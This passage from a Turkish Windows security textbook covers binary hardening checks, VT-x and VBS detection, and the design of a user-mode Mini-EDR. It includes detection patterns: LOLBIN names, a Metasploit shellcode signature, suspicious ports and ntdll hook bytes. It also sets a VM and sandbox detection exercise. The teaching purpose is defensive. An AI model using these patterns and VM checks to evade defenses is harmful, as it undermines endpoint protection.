              dllChars & IMAGE_DLLCHARACTERISTICS_NO_BIND);
    PrintFlag("App Container", 
              dllChars & IMAGE_DLLCHARACTERISTICS_APPCONTAINER);
    PrintFlag("Terminal Server Aware", 
              dllChars & IMAGE_DLLCHARACTERISTICS_TERMINAL_SERVER_AWARE);
    
    // Stack cookie (/GS) — Load Config Directory'den kontrol
    auto& loadConfig = opt.DataDirectory[IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG];
    bool hasLoadConfig = loadConfig.VirtualAddress != 0 && loadConfig.Size > 0;
    PrintFlag("/GS Stack Cookie (Load Config)", hasLoadConfig);
    
    if (hasLoadConfig) {
        auto* cfg = reinterpret_cast<IMAGE_LOAD_CONFIG_DIRECTORY*>(
            base + loadConfig.VirtualAddress);
        PrintFlag("  SecurityCookie set", cfg->SecurityCookie != 0);
        
        // CFG detayları
        if (dllChars & IMAGE_DLLCHARACTERISTICS_GUARD_CF) {
            PrintFlag("  CFG Function Table", cfg->GuardCFFunctionTable != 0);
            std::cout << "    CFG Function Count: " << cfg->GuardCFFunctionCount << std::endl;
        }
    }
    
    // Skor
    int score = 0, maxScore = 5;
    if (dllChars & IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE) score++;
    if (dllChars & IMAGE_DLLCHARACTERISTICS_HIGH_ENTROPY_VA) score++;
    if (dllChars & IMAGE_DLLCHARACTERISTICS_NX_COMPAT) score++;
    if (dllChars & IMAGE_DLLCHARACTERISTICS_GUARD_CF) score++;
    if (hasLoadConfig) score++;
    
    std::cout << "\n  Guvenlik skoru: " << score << "/" << maxScore << std::endl;
    if (score >= 4) std::cout << "  [IYI] Binary iyi korunmus ✓" << std::endl;
    else if (score >= 2) std::cout << "  [ORTA] Bazi korumalar eksik" << std::endl;
    else std::cout << "  [KOTU] Ciddi guvenlik eksiklikleri!" << std::endl;
    
    return 0;
}
```

---

## 29.5 — Secure SDLC Özeti

```
Güvenli Yazılım Geliştirme Yaşam Döngüsü:

1. Threat Modeling (Tasarım)
   → STRIDE: Spoofing, Tampering, Repudiation, Info Disclosure, DoS, Elevation
   → Her bileşen için tehdit senaryosu
   
2. Secure Coding (Geliştirme)
   → Bu bölümdeki 5 kural
   → Compiler bayrakları aktif
   → RAII + smart pointer zorunlu
   
3. Static Analysis (Build)
   → /analyze, PVS-Studio, Coverity, clang-tidy
   → Her commit'te otomatik çalıştır
   
4. Dynamic Analysis (Test)
   → AddressSanitizer (ASan): buffer overflow, use-after-free
   → ThreadSanitizer (TSan): data race
   → MemorySanitizer (MSan): uninitialized read
   
5. Fuzzing (Test)
   → libFuzzer, AFL, WinAFL
   → Parser, decoder, file reader kodlarını fuzzla
   
6. Code Review (Review)
   → Güvenlik odaklı review checklist
   → Her raw pointer, her cast, her VirtualAlloc gözden geçir
   
7. Penetration Test (Deploy)
   → Dış güvenlik testi
   → Red team / blue team egzersizi
```

---

## 29.6 — Bölüm Özeti

| Kavram | Kategori | Öncelik |
|--------|----------|---------|
| Windows Hardening checklist | OS konfigürasyon | ★★★★★ |
| ASR kuralları | Defender policy | ★★★★ |
| Buffer overflow koruması | Güvenli kod | ★★★★★ |
| Integer overflow kontrolü | Güvenli kod | ★★★★ |
| Format string koruması | Güvenli kod | ★★★★ |
| UAF → RAII/smart pointer | Güvenli kod | ★★★★★ |
| Compiler bayrakları | Build pipeline | ★★★★★ |
| Sanitizer'lar | Test | ★★★★ |

| Proje | Teknik | Perspektif |
|-------|--------|-----------|
| `security_flags_checker.cpp` | PE DllCharacteristics + Load Config analizi | Savunma — binary audit |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Binary Auditor" (Orta)
Dizindeki tüm .exe ve .dll dosyalarını tarayarak güvenlik skoru oluşturan araç:
- ASLR, DEP, CFG, /GS, High Entropy kontrol et
- Skor < 3 olan dosyaları `[ZAYIF]` olarak işaretle
- CSV rapor üret

### Ödev 2: "Secure Code Linter" (İleri)
C++ kaynak kodunu tarayarak yaygın güvenlik açıklarını arayan basit statik analiz:
- `strcpy`, `sprintf`, `gets`, `scanf` kullanımı → `[VULN: Buffer Overflow]`
- `printf(var)` pattern'i → `[VULN: Format String]`
- `delete p; ... p->` pattern'i → `[VULN: Use-After-Free risk]`
- `new` without `delete` → `[VULN: Memory Leak risk]`
- Rapor: dosya:satır → açıklama

### Ödev 3: "CIS Benchmark Checker" (İleri)
CIS (Center for Internet Security) Windows benchmark'ına göre sistem uyumluluğunu kontrol eden araç yaz:
- SMBv1 durumu (Registry + `sc query mrxsmb10`)
- LLMNR durumu (`HKLM\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient\EnableMulticast`)
- PowerShell Script Block Logging durumu
- LSA Protection (RunAsPPL) durumu
- Windows Firewall profil durumları (Domain, Private, Public)
- Her kontrol için: `[UYUMLU ✓]` / `[UYUMSUZ ✗]` + CIS referans numarası
- Sonuçları hem konsola hem JSON dosyasına yaz
- **İpucu:** `ReadRegDword` fonksiyonunu bölümdeki `kernel_integrity.cpp`'den al

---

*Sonraki Bölüm: **Bölüm 30 — İleri Konular: Hypervisor, VT-x, eBPF Benzerlikleri ve Gelecek Trendler***



# BÖLÜM 30: İleri Konular — Hypervisor, VT-x, Windows Sandbox ve Gelecek Trendler

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Bugünün ileri konusu yarının temel bilgisidir. Hypervisor güvenliği, 5 yıl önce niş bir alandı — bugün her EDR'ın çekirdeğidir."*

---

## 30.0 — Bu Bölümde Ne Öğreneceksin?

> **Ön Koşullar:** Bölüm 9 (Mimari — Ring 0/3), 15 (Kernel Driver), 24 (EDR Mimarisi), 27 (Rootkit)

- **Sanallaştırma temelleri**: VT-x/AMD-V, VMCS, VM Exit/Entry
- **Windows Hypervisor Platform (WHP)** ve Hyper-V mimarisi
- **VBS (Virtualization-Based Security)**: Secure Kernel, Credential Guard nasıl çalışır
- **Windows Sandbox** ve container izolasyonu
- **eBPF benzerlikleri**: ETW, kernel callback vs Linux eBPF karşılaştırması
- Geleceğin güvenlik trendleri: Rust kernel modülleri, Pluton, CHERI

> [!NOTE] **Modern C++ Disiplini**
> Bu bölüm büyük ölçüde kavramsal olup, ileri mimari bilgi sunar. Kod örnekleri CPUID intrinsic ve WHP API kullanır.

---

## 30.1 — Sanallaştırma Temelleri: VT-x

### 🏘️ Köylü Mantığı

Normal bilgisayar: tek OS, tüm donanıma erişir. Sanallaştırma: bir "süper OS" (hypervisor) birden fazla OS'u aynı anda çalıştırır. Her OS kendi dünyasında olduğunu sanır ama aslında hypervisor kontrol eder — tıpkı Bölüm 14'teki sanal bellek illüzyonu gibi, ama OS seviyesinde.

### 🔬 Teknik Derinlik

```
x86 Sanallaştırma Seviyeleri:

         ┌────────────────────────────────────┐
Ring -1   │ Hypervisor (VMX Root Mode)         │
         │ - VMCS (Virtual Machine Control)   │
         │ - VM Exit/Entry yönetimi           │
         │ - EPT (Extended Page Tables)        │
         └────────────┬───────────────────────┘
                      │
         ┌────────────┼───────────────────────┐
Ring 0    │ Guest OS Kernel (VMX Non-Root)     │
         │ - "Normal" kernel gibi çalışır      │
         │ - Privileged instruction → VM Exit  │
         └────────────┬───────────────────────┘
                      │
Ring 3    │ User-Mode Applications             │
         └────────────────────────────────────┘

Kritik Kavramlar:

VMCS (Virtual Machine Control Structure):
  → Her sanal CPU (vCPU) için bir VMCS
  → Guest state: RIP, RSP, CR3, segment registers...
  → Host state: hypervisor'ün register'ları
  → VM-execution controls: hangi olaylar VM Exit tetikler
  → Exit information: neden exit oldu

VM Exit: Guest'ten hypervisor'e geçiş (ör: CPUID, MSR erişimi, IO portu)
VM Entry: Hypervisor'den guest'e geçiş (VMLAUNCH / VMRESUME)

EPT (Extended Page Tables) / NPT (Nested Page Tables):
  → Guest sanal → Guest fiziksel → Host fiziksel (iki seviye çeviri)
  → Her guest kendi "fiziksel bellek" illüzyonuna sahip
```

### 📌 Mini Örnek: VT-x Destek Kontrolü

```cpp
// vtx_check.cpp
// Derleme: cl /EHsc /W4 /std:c++17 vtx_check.cpp

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <cstdint>
#include <intrin.h>
#include <array>
#include <string>
#include <bitset>

struct CpuFeatures {
    std::string vendor;
    std::string brand;
    bool vtx;           // Intel VT-x
    bool svm;           // AMD-V (SVM)
    bool ept;           // Extended Page Tables (SLAT)
    bool hypervisor;    // Hypervisor zaten aktif
    bool mbec;          // Mode-Based Execute Control
};

CpuFeatures DetectFeatures() {
    CpuFeatures f = {};
    int info[4];
    
    // Vendor string
    __cpuid(info, 0);
    char vendor[13] = {};
    memcpy(vendor + 0, &info[1], 4);  // EBX
    memcpy(vendor + 4, &info[3], 4);  // EDX
    memcpy(vendor + 8, &info[2], 4);  // ECX
    f.vendor = vendor;
    
    // Brand string
    char brand[49] = {};
    for (uint32_t i = 0x80000002; i <= 0x80000004; i++) {
        __cpuid(info, i);
        memcpy(brand + (i - 0x80000002) * 16, info, 16);
    }
    f.brand = brand;
    
    // Feature flags (CPUID leaf 1)
    __cpuid(info, 1);
    uint32_t ecx = info[2];
    
    f.vtx = (ecx >> 5) & 1;         // ECX bit 5: VMX
    f.hypervisor = (ecx >> 31) & 1;  // ECX bit 31: Hypervisor present
    
    // AMD SVM check
    if (f.vendor == "AuthenticAMD") {
        __cpuid(info, 0x80000001);
        f.svm = (info[2] >> 2) & 1;  // ECX bit 2: SVM
    }
    
    // SLAT (EPT/NPT) — IA32_VMX_EPT_VPID_CAP MSR ile kontrol edilir
    // User-mode'dan MSR okunamaz, dolaylı kontrol:
    if (f.vtx || f.svm) {
        // Modern CPU'larda (2010+) SLAT var, Windows 10+ zorunlu kılar
        SYSTEM_INFO si;
        GetNativeSystemInfo(&si);
        f.ept = (si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_AMD64);
    }
    
    return f;
}

int main() {
    std::cout << "=== VT-x / AMD-V Destek Kontrolu ===" << std::endl;
    
    auto f = DetectFeatures();
    
    std::cout << "\n-- CPU Bilgisi --" << std::endl;
    std::cout << "  Vendor : " << f.vendor << std::endl;
    std::cout << "  Model  : " << f.brand << std::endl;
    
    std::cout << "\n-- Sanallastirma Destegi --" << std::endl;
    
    auto Print = [](const char* name, bool val) {
        std::cout << "  " << std::left << std::setw(30) << name
                  << (val ? "[DESTEKLENIYOR ✓]" : "[YOK ✗]") << std::right << std::endl;
    };
    
    Print("Intel VT-x (VMX)", f.vtx);
    Print("AMD-V (SVM)", f.svm);
    Print("SLAT (EPT/NPT)", f.ept);
    Print("Hypervisor Aktif", f.hypervisor);
    
    if (f.hypervisor) {
        // Hypervisor vendor string (CPUID leaf 0x40000000)
        int info[4];
        __cpuid(info, 0x40000000);
        char hvVendor[13] = {};
        memcpy(hvVendor + 0, &info[1], 4);
        memcpy(hvVendor + 4, &info[2], 4);
        memcpy(hvVendor + 8, &info[3], 4);
        std::cout << "  Hypervisor     : " << hvVendor << std::endl;
        
        if (std::string(hvVendor) == "Microsoft Hv")
            std::cout << "    → Windows Hyper-V / WHP aktif" << std::endl;
        else if (std::string(hvVendor) == "VMwareVMware")
            std::cout << "    → VMware altinda calisiyorsun" << std::endl;
        else if (std::string(hvVendor) == "KVMKVMKVM")
            std::cout << "    → KVM altinda calisiyorsun" << std::endl;
    }
    
    // VBS durumu
    std::cout << "\n-- Windows Guvenlik Sanallastirmasi --" << std::endl;
    
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Control\\DeviceGuard", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        DWORD vbs = 0, size = sizeof(DWORD), type;
        RegQueryValueExA(hKey, "EnableVirtualizationBasedSecurity", nullptr, &type,
                          reinterpret_cast<LPBYTE>(&vbs), &size);
        Print("VBS (Virtualization-Based Security)", vbs == 1);
        
        DWORD hvci = 0;
        size = sizeof(DWORD);
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
            "SYSTEM\\CurrentControlSet\\Control\\DeviceGuard\\Scenarios\\HypervisorEnforcedCodeIntegrity",
            0, KEY_READ, &hKey) == ERROR_SUCCESS) {
            RegQueryValueExA(hKey, "Enabled", nullptr, &type,
                              reinterpret_cast<LPBYTE>(&hvci), &size);
        }
        Print("HVCI (Hypervisor Code Integrity)", hvci == 1);
        RegCloseKey(hKey);
    }
    
    // Güvenlik etkileri
    std::cout << "\n-- Guvenlik Etkileri --" << std::endl;
    std::cout << "  VT-x/AMD-V → Hyper-V, WSL2, Windows Sandbox, VBS" << std::endl;
    std::cout << "  VBS + HVCI → Kernel bellek W^X koruması (rootkit engeli)" << std::endl;
    std::cout << "  Credential Guard → LSASS izolasyonu (mimikatz engeli)" << std::endl;
    std::cout << "  MBEC → Kernel W^X bile NX bypass'ını engeller" << std::endl;
    
    return 0;
}
```

---

## 30.2 — VBS ve Secure Kernel

### 🔬 Teknik Derinlik

```
VBS (Virtualization-Based Security) Mimarisi:

┌──────────────────────────────────────────────────────────┐
│ Hypervisor (Hyper-V / WHP)                    Ring -1    │
├────────────────────────┬─────────────────────────────────┤
│ VTL 0 (Normal World)  │ VTL 1 (Secure World)            │
│                        │                                 │
│ NT Kernel (ntoskrnl)   │ Secure Kernel (securekernel.exe)│
│ Normal drivers         │ Credential Guard (lsaiso.exe)   │
│ Normal processes       │ Trustlets (izole process'ler)   │
│                        │ HVCI enforcement                │
│                        │                                 │
│ NTOS memory:           │ SK memory:                      │
│ HVCI → W^X enforced    │ Tamamen izole — VTL 0 göremez   │
├────────────────────────┴─────────────────────────────────┤
│ VTL = Virtual Trust Level                                │
│ VTL 0 → Normal OS (saldırgan ele geçirse bile)           │
│ VTL 1 → Güvenli bölge (VTL 0'dan ERİŞİLEMEZ)           │
└──────────────────────────────────────────────────────────┘

VBS Ne Korur:
  ✓ Credential Guard: NTLM hash, Kerberos ticket → VTL 1'de
    → mimikatz LSASS dump'ı yapsa bile credential'lar VTL 0'da DEĞİL
  ✓ HVCI: Kernel bellek sayfaları W^X enforced
    → Kernel exploit ile kod yazılamaz (sayfa hem W hem X olamaz)
  ✓ Secure Launch: DRTM ile boot zinciri doğrulama
```

---

## 30.3 — Windows Sandbox ve Container İzolasyonu

```
Windows Sandbox:
  → Geçici, izole Windows ortamı (snapshot tabanlı)
  → Base image: host OS'un imajından türetilir (CoW — Copy-on-Write)
  → Kapanınca tüm değişiklikler SİLİNİR
  → Kullanım: şüpheli dosyayı güvenle çalıştırma

WSL2 (Windows Subsystem for Linux 2):
  → Gerçek Linux kernel'i (Hyper-V VM'de)
  → Hafif VM (2 saniyede boot)
  → Linux forensic araçları Windows'ta çalıştırılabilir

Docker on Windows:
  → Windows Containers: process + namespace izolasyonu
  → Linux Containers: WSL2 üzerinde çalışır
  → Hyper-V Containers: her container ayrı VM (en güçlü izolasyon)
```

---

## 30.4 — ETW vs eBPF: Cross-Platform Karşılaştırma

```
                       Windows ETW              Linux eBPF
                      ──────────────            ──────────
Katman                Kernel + User             Kernel (JIT compile)
Programlama           XML manifest / C API      C → BPF bytecode
Güvenlik              Admin yetkisi gerekir     root veya CAP_BPF
Çalışma zamanı        Event callback            In-kernel VM (sandbox)
Performans            Düşük overhead            Çok düşük overhead
Tracing               Evet (ETW session)        Evet (bpftrace, perf)
Network               Evet (provider)           Evet (XDP, TC)
Security monitoring   Evet (Defender, EDR)      Evet (Falco, Cilium)
Programmatic          EvtQuery, TraceEvent      libbpf, bcc
Kernel hooking        Hayır (sadece event)      kprobes, tracepoints
Map/Storage           Hayır (callback'te işle)  Evet (BPF maps)

Ortak Nokta: İkisi de kernel telemetrisi sağlar, güvenlik izlemesi yapar.
Fark: eBPF programlanabilir kernel VM; ETW event publish/subscribe.
```

---

## 30.5 — Gelecek Trendler

```
2025-2030 Güvenlik Trendleri:

1. Rust in Kernel
   → Windows: bazı kernel bileşenleri Rust'a taşınıyor
   → Linux: Rust kernel modülü desteği (6.1+)
   → Neden: Memory safety hataları (CVE'lerin %70'i) ortadan kalkar

2. Microsoft Pluton (Security Processor)
   → TPM'in evrimi — CPU'ya gömülü güvenlik işlemcisi
   → Firmware güncellemesi Windows Update ile
   → Donanım seviyesinde key storage ve attestation

3. CHERI (Capability Hardware Enhanced RISC Instructions)
   → Pointer'lara donanım seviyesinde capability (yetki) eklenir
   → Buffer overflow, use-after-free DONANIM SEVİYESİNDE engellenir
   → Arm Morello platformunda test ediliyor

4. Confidential Computing
   → AMD SEV-SNP, Intel TDX, Arm CCA
   → VM belleği host'tan bile okunamaz (şifreli)
   → Cloud güvenliği: "cloud provider'a güvenmek zorunda değilsin"

5. AI-Powered EDR
   → Davranış analizi → ML modelleri ile anomali tespiti
   → Saldırgan da AI kullanıyor → adversarial ML
   → Kedi-fare oyunu yeni boyut kazanıyor

6. Post-Quantum Cryptography
   → RSA, ECC → kuantum bilgisayarla kırılabilecek
   → NIST PQC standartları: CRYSTALS-Kyber, CRYSTALS-Dilithium
   → Windows/BCrypt → PQC algoritma desteği gelecek
```

---

## 30.6 — Bölüm Özeti

| Kavram | Katman | Neden Önemli |
|--------|--------|-------------|
| VT-x/AMD-V | CPU | Sanallaştırmanın temeli |
| VBS | Hypervisor | Kernel bile compromised olsa credential'lar güvende |
| HVCI | Hypervisor | Kernel W^X — rootkit'e karşı güçlü savunma |
| EPT/NPT | CPU | Guest bellek izolasyonu |
| Windows Sandbox | VM | Güvenli analiz ortamı |
| ETW vs eBPF | Telemetri | Cross-platform monitoring bilgisi |

| Proje | Teknik | Perspektif |
|-------|--------|-----------|
| `vtx_check.cpp` | CPUID + registry ile sanallaştırma ve VBS durum kontrolü | Analiz |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Full System Security Audit" (Orta)
Tek bir araçta birleştir:
- VT-x/AMD-V desteği (CPUID)
- VBS/HVCI/Credential Guard durumu (Registry)
- Secure Boot durumu (Firmware variable)
- DEP, ASLR, CFG sistem geneli durumu
- Yüklü EDR driver listesi
- Sonuç: güvenlik skoru + iyileştirme önerileri

### Ödev 2: "Hypervisor Detector" (İleri)
Mevcut ortamın bare-metal mi yoksa VM mi olduğunu tespit eden araç:
- CPUID hypervisor bit (leaf 1, ECX[31])
- Hypervisor vendor (leaf 0x40000000)
- Timing-based detection (RDTSC farkı)
- Registry/WMI bilgisi ile doğrulama
- Bilinen sandbox/VM artifact'leri (VMware Tools, VBoxGuest)

---

## 🏆 PART V CHECKPOINT PROJESİ: "Full Security Assessment"

> Bu proje, Part V'te (Bölüm 23-30) öğrendiğiniz tüm güvenlik bilgilerini birleştirir.

### Proje Gereksinimleri

Tek bir EXE'de kapsamlı güvenlik değerlendirmesi yapan araç:

```
Kullanım: security_assessment.exe [--json output.json]

Modüller:
1. Sistem Güvenliği (Böl.29)
   - Hardening checklist kontrolleri (VBS, HVCI, DEP, ASLR, Secure Boot)
   - ASR kuralları durumu

2. Binary Audit (Böl.29)
   - System32'deki kritik EXE'lerin güvenlik bayrakları
   - /GS, /DYNAMICBASE, /NXCOMPAT, /GUARD:CF kontrolü

3. EDR Durum (Böl.24)
   - ntdll hook kontrolü
   - EDR driver tespiti
   - Sysmon kurulu mu?

4. Forensic Artifact (Böl.28)
   - Şüpheli prefetch dosyaları
   - Persistence registry key'leri
   - Son başarısız giriş denemeleri

5. Sanallaştırma (Böl.30)
   - VT-x/AMD-V durumu
   - Hypervisor tespiti

Çıktı:
  - Kategori bazında güvenlik skoru
  - Risk seviyesi (Düşük/Orta/Yüksek/Kritik)
  - İyileştirme önerileri
  - JSON rapor (--json ile)
```

Bu projeyi tamamladıysanız, **Bölüm 31 (Mini-EDR Capstone)** için hazırsınız!

---

*Sonraki ve Son Bölüm: **Bölüm 31 — Capstone Proje: Mini-EDR (Tüm kitabın birleşimi)***


# BÖLÜM 31: Capstone Proje — Mini-EDR: Tüm Bilgileri Birleştir

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Bir konuyu gerçekten bilip bilmediğini anlamanın tek yolu, onu sıfırdan inşa etmektir."*

---

## 31.0 — Bu Proje Nedir?

Bu, kitabın son bölümüdür ve bir **Endpoint Detection & Response (EDR)** aracının basitleştirilmiş versiyonunu sıfırdan yazmayı hedefler. Bu proje, Part I-V'te öğrendiğiniz tüm bilgileri tek bir çalışan sistemde birleştirir.

### Bu Proje Ne DEĞİLDİR
- ❌ Production-ready bir EDR (CrowdStrike, SentinelOne değil)
- ❌ Kernel driver gerektiren bir sistem (tamamen user-mode)
- ❌ Bir kopyala-yapıştır alıştırması

### Bu Proje NEDİR
- ✅ Part I-V'teki her kavramı kullanarak tasarlanmış bir mühendislik projesi
- ✅ Her modülü bağımsız yazdıktan sonra birleştireceğiniz bir mimari
- ✅ Portfolio'ya konulabilecek kalibrede bir güvenlik aracı

---

## 31.1 — Mimari Genel Bakış

```
Mini-EDR Mimarisi:

┌─────────────────────────────────────────────────────┐
│                    MiniEDR.exe                       │
│                 (Windows Service)                    │
├─────────────────────────────────────────────────────┤
│                                                     │
│  ┌─────────────┐  ┌──────────────┐  ┌────────────┐ │
│  │ PE Scanner  │  │  Process     │  │  Memory    │ │
│  │ (Bölüm 10)  │  │  Monitor     │  │  Scanner   │ │
│  │             │  │  (Bölüm 12)  │  │  (Bölüm 14)│ │
│  └─────────────┘  └──────────────┘  └────────────┘ │
│                                                     │
│  ┌─────────────┐  ┌──────────────┐  ┌────────────┐ │
│  │ Hook        │  │  Network     │  │  Crypto    │ │
│  │ Detector    │  │  Logger      │  │  Engine    │ │
│  │ (Bölüm 11)  │  │  (Bölüm 17)  │  │  (Bölüm 22)│ │
│  └─────────────┘  └──────────────┘  └────────────┘ │
│                                                     │
│  ┌─────────────────────────────────────────────────┐│
│  │              Event Engine & Logger               ││
│  │    (RAII: Böl.19, Concurrency: Böl.18)          ││
│  └─────────────────────────────────────────────────┘│
│                                                     │
│  ┌─────────────────────────────────────────────────┐│
│  │         Service Wrapper (Bölüm 8)               ││
│  └─────────────────────────────────────────────────┘│
└─────────────────────────────────────────────────────┘
```

---

## 31.2 — Modül 1: PE Scanner

**Kullanılan bilgi:** Bölüm 2 (hex), 10 (PE format), 22 (hash)

### Görevler:
1. Belirtilen dizindeki tüm `.exe` ve `.dll` dosyalarını tara
2. Her dosya için:
   - SHA-256 hash hesapla (BCrypt — Böl.22)
   - PE header doğrula (MZ + PE signature)
   - Section bayraklarını kontrol et
   - Entry point'in `.text` section'ı içinde mi kontrol et
3. **Alert:** Section'da RWX izin (Write + Execute) varsa → `[ALERT] Suspicious section`

```cpp
// Modül arayüzü (header):
struct PeScanResult {
    std::wstring filePath;
    std::string  sha256;
    bool         validPE;
    uint16_t     machine;
    uint32_t     entryPointRVA;
    int          sectionCount;
    bool         hasRWXSection;     // Alert trigger
    std::string  rwxSectionName;
};

class PeScanner {
public:
    PeScanResult ScanFile(const std::wstring& path);
    std::vector<PeScanResult> ScanDirectory(const std::wstring& dir);
};
```

---

## 31.3 — Modül 2: Process Monitor

**Kullanılan bilgi:** Bölüm 8 (API), 12 (process/thread, PEB, TEB)

### Görevler:
1. Her N saniyede çalışan process'leri snapshot al (CreateToolhelp32Snapshot)
2. Yeni başlayan process'leri tespit et (önceki snapshot ile karşılaştır)
3. Her yeni process için:
   - PID, PPID, image path, command line
   - PEB'den modül listesi
   - Thread sayısı, başlangıç zamanı
4. **Alert:** Tipik LOLBIN'ler (powershell.exe, cmd.exe, certutil.exe, mshta.exe, wscript.exe) başlatılırsa uyarı ver

```cpp
struct ProcessEvent {
    DWORD       pid;
    DWORD       ppid;
    std::wstring imagePath;
    std::wstring commandLine;
    FILETIME    createTime;
    int         threadCount;
    bool        isLolbin;
};

class ProcessMonitor {
    std::map<DWORD, ProcessEvent> previousSnapshot_;
public:
    std::vector<ProcessEvent> Poll();  // Yeni process'leri döndür
};
```

---

## 31.4 — Modül 3: Memory Scanner

**Kullanılan bilgi:** Bölüm 14 (virtual memory, VirtualQuery), 12 (process handle)

### Görevler:
1. Belirtilen process'in tüm bellek bölgelerini tara (VirtualQueryEx)
2. **Alert koşulları:**
   - `PAGE_EXECUTE_READWRITE` izinli bölge (RWX) → muhtemel shellcode
   - `MEM_PRIVATE` + executable ama dosya mapping'i olmayan bölge → injected code
   - Guard page'li bölgelerin anormal sayıda olması
3. Şüpheli bölgelerin ilk 64 byte'ını hex dump et
4. Bilinen shellcode signature'larını ara (ör: `\xfc\x48\x83\xe4\xf0` — Metasploit x64)

```cpp
struct MemoryAlert {
    DWORD       pid;
    uintptr_t   baseAddress;
    SIZE_T      regionSize;
    DWORD       protect;
    DWORD       type;
    std::string reason;
    std::vector<uint8_t> firstBytes;  // İlk 64 byte
};

class MemoryScanner {
public:
    std::vector<MemoryAlert> ScanProcess(DWORD pid);
};
```

---

## 31.5 — Modül 4: API Hook Detector

**Kullanılan bilgi:** Bölüm 3 (assembly), 11 (IAT/EAT), 13 (syscall stubs)

### Görevler:
1. ntdll.dll'in kritik fonksiyonlarını kontrol et:
   - `NtCreateFile`, `NtOpenProcess`, `NtAllocateVirtualMemory`, `NtWriteVirtualMemory`, `NtCreateThreadEx`
2. Her fonksiyonun ilk 8 byte'ını oku
3. Beklenen pattern ile karşılaştır:
   - Normal: `4C 8B D1, B8 XX 00 00 00` (mov r10, rcx; mov eax, syscall_number)
   - Hooked: `E9 XX XX XX XX` (JMP) veya `FF 25` (JMP [rip+offset])
4. **Alert:** Hook tespit edilirse → hangi fonksiyon, hangi adrese yönlendirilmiş

```cpp
struct HookAlert {
    std::string functionName;
    uintptr_t   originalAddress;
    uint8_t     expectedBytes[8];
    uint8_t     actualBytes[8];
    bool        isHooked;
    uintptr_t   hookTarget;  // JMP hedefi (hook varsa)
};

class HookDetector {
public:
    std::vector<HookAlert> CheckNtdll();
};
```

---

## 31.6 — Modül 5: Network Logger

**Kullanılan bilgi:** Bölüm 17 (Winsock, TCP tablo), 8 (API)

### Görevler:
1. Aktif TCP bağlantılarını periyodik olarak sorgula (GetExtendedTcpTable)
2. Her bağlantı için: local/remote IP:port, PID, durum
3. **Alert:** Bilinen kötü niyetli portlar (4444, 5555, 8888), veya dışarıya bağlantı kuran beklenmedik process'ler

```cpp
struct NetworkEvent {
    DWORD       pid;
    std::string localAddr;
    uint16_t    localPort;
    std::string remoteAddr;
    uint16_t    remotePort;
    std::string state;
    bool        suspicious;
    std::string suspiciousReason;
};

class NetworkLogger {
public:
    std::vector<NetworkEvent> GetConnections();
};
```

---

## 31.7 — Modül 6: Crypto Engine

**Kullanılan bilgi:** Bölüm 22 (AES-GCM, SHA-256, HMAC)

### Görevler:
1. Tüm log dosyalarını AES-256-GCM ile şifrele (at-rest encryption)
2. Log girişlerini HMAC-SHA256 ile bütünlük korumasına al
3. Master key'i PBKDF2 ile parola tabanlı türet
4. Log dosya formatı: `[salt:16][nonce:12][tag:16][encrypted_json]`

---

## 31.8 — Modül 7: Event Engine & Logger

**Kullanılan bilgi:** Bölüm 18 (concurrency), 19 (RAII, smart pointers)

### Görevler:
1. Lock-free veya mutex-protected event queue
2. Tüm modüllerden gelen alert'leri merkezi kuyrukta topla
3. Console'a renkli çıktı + dosyaya JSON log
4. Her kaynak RAII ile yönetilmeli — exception fırlatılsa bile kaynak sızıntısı olmamalı

```cpp
enum class AlertSeverity { Info, Warning, Critical };

struct Alert {
    AlertSeverity       severity;
    std::string         module;     // "PE", "Process", "Memory", "Hook", "Network"
    std::string         message;
    std::chrono::system_clock::time_point timestamp;
};

class EventEngine {
    std::mutex mutex_;
    std::vector<Alert> alerts_;
    std::ofstream logFile_;
public:
    void Submit(Alert alert);
    void DumpToConsole();
    void FlushToFile();
};
```

---

## 31.9 — Modül 8: Service Wrapper

**Kullanılan bilgi:** Bölüm 8 (Windows Service)

### Görevler:
1. `ServiceMain` + `ServiceCtrlHandler` ile SCM'ye kayıt
2. Stop sinyalinde tüm modülleri graceful shutdown
3. Heartbeat logging (periyodik "alive" mesajı)
4. Konsoldan da çalışabilme (debug modu)

---

## 31.10 — Bileşenleri Birleştirme

### Önerilen Geliştirme Sırası:

```
Aşama 1: Temel Altyapı (Hafta 1)
  → EventEngine + Logger
  → RAII handle wrapper (daha önce yazdınız)
  → Konsol çıktı formatı

Aşama 2: Pasif Tarayıcılar (Hafta 2)
  → PeScanner (dosya tarama)
  → MemoryScanner (bellek tarama)
  → HookDetector (ntdll kontrolü)

Aşama 3: Aktif Monitor'ler (Hafta 3)
  → ProcessMonitor (yeni process tespiti)
  → NetworkLogger (TCP bağlantıları)

Aşama 4: Güvenlik & Servis (Hafta 4)
  → CryptoEngine (log şifreleme)
  → ServiceWrapper (Windows servisi)
  → Entegrasyon testi
```

### Derleme:

```batch
:: Tüm modülleri tek EXE olarak derle
cl /EHsc /W4 /std:c++17 /O2 ^
   main.cpp pe_scanner.cpp process_monitor.cpp ^
   memory_scanner.cpp hook_detector.cpp ^
   network_logger.cpp crypto_engine.cpp ^
   event_engine.cpp service_wrapper.cpp ^
   /Fe:MiniEDR.exe ^
   bcrypt.lib Ws2_32.lib Advapi32.lib Iphlpapi.lib psapi.lib

:: Servis olarak kur
sc create MiniEDR binPath= "C:\path\to\MiniEDR.exe"
sc start MiniEDR
```

---

## 31.11 — Değerlendirme Kriterleri

| Kriter | Puan | Açıklama |
|--------|------|----------|
| Derlenir ve çalışır | 10 | cl ile temiz derleme, temel çalışma |
| PE Scanner çalışır | 15 | Hash, section bayrakları, RWX tespiti |
| Process Monitor çalışır | 15 | Yeni process tespiti, LOLBIN uyarısı |
| Memory Scanner çalışır | 15 | RWX bölge, unbacked exec tespiti |
| Hook Detector çalışır | 10 | ntdll hook kontrolü |
| Network Logger çalışır | 10 | TCP tablo, şüpheli port tespiti |
| Crypto Engine çalışır | 10 | AES-GCM log şifreleme |
